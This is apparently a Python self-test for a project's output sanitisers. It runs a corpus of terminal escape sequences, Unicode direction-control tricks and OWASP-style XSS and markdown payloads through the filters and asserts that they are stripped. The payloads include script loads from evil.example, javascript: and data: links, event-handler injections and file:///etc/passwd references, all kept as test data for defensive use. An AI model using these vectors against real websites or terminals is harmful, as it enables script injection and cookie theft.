"""Output filters on an attack corpus.

Sources: CWE-150 (terminal escape sequences: CSI, OSC 0/8/52, DCS, C1),
Trojan Source CVE-2021-42574 (direction controls), OWASP XSS Filter Evasion
Cheat Sheet (HTML vectors), markdown-it security notes (script links).
"""
import ast
import re
import unicodedata
from pathlib import Path

import sys
# Run isolated (python -I, as « security selftest » does), Python leaves the directory of the script out of the
# import path: put it first, so that vcgtest and the packages are taken from beside this file and from nowhere else.
sys.path.insert(0, str(Path(__file__).resolve().parent))
import vcgtest  # noqa: E402

# Optional arguments: the interface file to check (default: the one beside
# this file) and --strict, which makes missing libraries a failure (exit 3).
arguments = [a for a in sys.argv[1:] if a != "--strict"]
tree = vcgtest.tree(Path(arguments[0]).parent if arguments else None)
names = {"clean", "clean_block", "description_libraries", "description_html", "description_text"}
body = [n for n in tree.body if (isinstance(n, ast.FunctionDef) and n.name in names)
        or (isinstance(n, ast.Assign) and getattr(n.targets[0], "id", "") in ("DESCRIPTION_LIMIT", "DESCRIPTION_TAGS"))]
ns = {"re": re}
ns["config"] = vcgtest.config
exec(compile(ast.Module(body=body, type_ignores=[]), "test", "exec"), ns)
clean, clean_block, description_text = ns["clean"], ns["clean_block"], ns["description_text"]

ESC, BEL, CSI, OSC, DCS = "\x1b", "\x07", "\x9b", "\x9d", "\x90"
RLO, LRI, PDI, PDF, LRE, RLI = (chr(c) for c in (0x202E, 0x2066, 0x2069, 0x202C, 0x202A, 0x2067))
TERMINAL = [
    f"{ESC}[2J{ESC}[H effacement",
    f"{ESC}]52;c;ZWNobyBwd25lZA=={BEL} presse-papiers",
    f"{ESC}]8;;https://evil.example{ESC}\\lien{ESC}]8;;{ESC}\\",
    f"{ESC}]0;root@banque{BEL} titre de fenetre",
    f"{ESC}P$q m{ESC}\\ requete d'etat",
    f"{ESC}[?1049h ecran secondaire",
    f"{CSI}31m rouge {OSC}0;x{BEL} {DCS}q",
    "retour\b\b\b\barriere et \r retour chariot",
    "nul\x00 del\x7f sonnerie\x07",
    f"access{RLO}{LRI}// admin{PDI}{LRI}",
    f"{LRE}embarque{PDF} {RLI}isole{PDI}",
    "tag" + chr(0xE0061) + chr(0xE0062) + " remplissage" + chr(0x3164) + chr(0x115F),
    "[bold red]balisage de l'outil[/bold red] [link=https://evil.example]x[/link]",
]


def assert_terminal_safe(text, where):
    for ch in text:
        if ch == "\n":
            continue
        category = unicodedata.category(ch)
        assert category not in ("Cc", "Cf", "Cs", "Zl", "Zp"), f"{where}: U+{ord(ch):04X} ({category}) reaches the terminal"


for sample in TERMINAL:
    assert_terminal_safe(clean(sample).replace("\n", ""), "clean")
    assert "\n" not in clean(sample), "clean keeps a line break"
    assert_terminal_safe(clean_block(sample + "\nligne\r\nsuivante"), "clean_block")
    assert_terminal_safe(description_text(sample + "\n\nparagraphe"), "description_text")
assert clean_block("a\r\nb\rc\nd") == "a\nb\nc\nd"

if ns["description_libraries"]() is None:
    print("Filtre du terminal OK ; nettoyage HTML non testé : nh3 ou html2text absent")
    raise SystemExit(3 if "--strict" in sys.argv[1:] else 0)

XSS = [
    "<SCRIPT SRC=https://evil.example/xss.js></SCRIPT>",
    "<script>alert('XSS')</script>",
    "<IMG SRC=\"javascript:alert('XSS');\">",
    "<IMG SRC=javascript:alert('XSS')>",
    "<IMG SRC=JaVaScRiPt:alert('XSS')>",
    "<IMG \"\"\"><SCRIPT>alert(\"XSS\")</SCRIPT>\">",
    "<IMG SRC=# onmouseover=\"alert('xxs')\">",
    "<IMG SRC=/ onerror=\"alert(String.fromCharCode(88,83,83))\"></img>",
    "<img src=x onerror=\"&#0000106&#0000097&#0000118&#0000097&#0000115&#0000099&#0000114&#0000105&#0000112&#0000116&#0000058&#0000097&#0000108&#0000101&#0000114&#0000116&#0000040&#0000039&#0000088&#0000083&#0000083&#0000039&#0000041\">",
    "<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#39;&#88;&#83;&#83;&#39;&#41;>",
    "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
    "<a href=\"jav\tascript:alert(1)\">clic</a>",
    "<a href=\"  javascript:alert(1)\">clic</a>",
    "<a href=\"vbscript:msgbox(1)\">clic</a>",
    "<a href=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">clic</a>",
    "<a onmouseover=\"alert(document.cookie)\" href=\"https://example.org\">clic</a>",
    "<svg/onload=alert('XSS')>",
    "<svg><script>alert(1)</script></svg>",
    "<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>",
    "<BODY ONLOAD=alert('XSS')>",
    "<IFRAME SRC=\"javascript:alert('XSS');\"></IFRAME>",
    "<iframe src=https://evil.example></iframe>",
    "<object data=\"javascript:alert(1)\"></object><embed src=\"https://evil.example/x.swf\">",
    "<STYLE>@import'https://evil.example/xss.css';</STYLE>",
    "<DIV STYLE=\"background-image: url(javascript:alert('XSS'))\">x</DIV>",
    "<META HTTP-EQUIV=\"refresh\" CONTENT=\"0;url=javascript:alert('XSS');\">",
    "<BASE HREF=\"javascript:alert('XSS');//\">",
    "<LINK REL=\"stylesheet\" HREF=\"javascript:alert('XSS');\">",
    "<form action=\"https://evil.example\"><input name=p><button>ok</button></form>",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>x</details>",
    "<img src=\"file:///etc/passwd\"><a href=\"file:///etc/passwd\">f</a>",
    "[clic](javascript:alert(1)) [clic](vbscript:x) [clic](data:text/html,<script>alert(1)</script>)",
    "<javascript:alert(1)> autolien",
    "![x](javascript:alert(1))",
    "<!--<img src=\"--><img src=x onerror=alert(1)//\">",
]
# What the sanitiser lets through is checked on its HTML output, with the
# parser of the standard library: tags, attributes and link schemes must all
# be on the allow-list, whatever the vector.
from html.parser import HTMLParser
from urllib.parse import urlsplit


class Audit(HTMLParser):
    def handle_starttag(self, tag, attrs):
        assert tag in ns["DESCRIPTION_TAGS"], f"tag <{tag}> survived"
        for name, value in attrs:
            # 0.29.10: no image address is kept (no request to a third party); links carry rel.
            assert (tag, name) in (("a", "href"), ("a", "rel"), ("img", "alt")), f"attribute {name} survived on <{tag}>"
            if name == "rel":
                assert value == "noopener noreferrer nofollow", f"rel {value!r}"
            if name in ("href", "src"):
                # A relative address (no scheme) cannot run anything; newer nh3 removes it as well.
                assert urlsplit((value or "").strip()).scheme.lower() in ("", "http", "https"), f"address {value!r} survived"


for vector in XSS:
    safe = ns["description_html"]("Avant\n\n" + vector + "\n\nApres")
    Audit(convert_charrefs=True).feed(safe)
    assert not re.search(r"(?i)<\s*(script|style|iframe)", safe), f"survived: {vector!r} -> {safe!r}"
    out = description_text("Avant\n\n" + vector + "\n\nApres")
    assert_terminal_safe(out, "description_text")
    # An element left open (style, comment) may swallow what follows it, as
    # in a browser; what precedes is always kept.
    assert "Avant" in out, f"text before lost: {vector!r} -> {out!r}"

# The layout is kept: headings, quote, table, list, link with its address,
# image replaced by its caption, line breaks.
markdown = """### **Big Order - Saison 1 (2016)** ![hevc](https://i.imgur.com/jhfvspr.png)

> Il y a dix ans, un grand cataclysme.

| Saison | Episodes |
| :---: | :---: |
| 01 | 10 |

- Rien a signaler
- [Nautiljon](https://www.nautiljon.com/animes/big-order.html)
"""
out = description_text(markdown)
assert "### Big Order - Saison 1 (2016) hevc" in out, out
assert "> Il y a dix ans" in out and "* Rien a signaler" in out, out
assert re.search(r"\| Saison +\| Episodes +\|", out) and re.search(r"\| 01 +\| 10 +\|", out), out
assert "[Nautiljon](https://www.nautiljon.com/animes/big-order.html)" in out, out
assert "imgur" not in out, out

html = """<center><font color="red" size="5"><b>Titre du film</b></font><br><img src="https://i.imgur.com/x.png" alt="affiche"><br>
<a href="https://example.org/fiche">Fiche</a><table><tr><th>Qualite</th><th>Audio</th></tr><tr><td>1080p</td><td>AAC</td></tr></table>
<ul><li>un</li><li>deux</li></ul></center>"""
out = description_text(html)
lines = [line.strip() for line in out.split("\n") if line.strip()]
assert lines[0] == "Titre du film" and "affiche" in lines[1], out
assert "[Fiche](https://example.org/fiche)" in out and "* un" in out and "* deux" in out, out
assert re.search(r"\| Qualite +\| Audio +\|", out) and re.search(r"\| 1080p +\| AAC +\|", out), out
assert description_text("Texte simple\nsur deux lignes\n\nparagraphe").split("\n")[0].strip() == "Texte simple"
print(f"Sortie : {len(TERMINAL)} attaques du terminal neutralisées, {len(XSS)} vecteurs HTML et Markdown retirés, mise en page conservée OK")
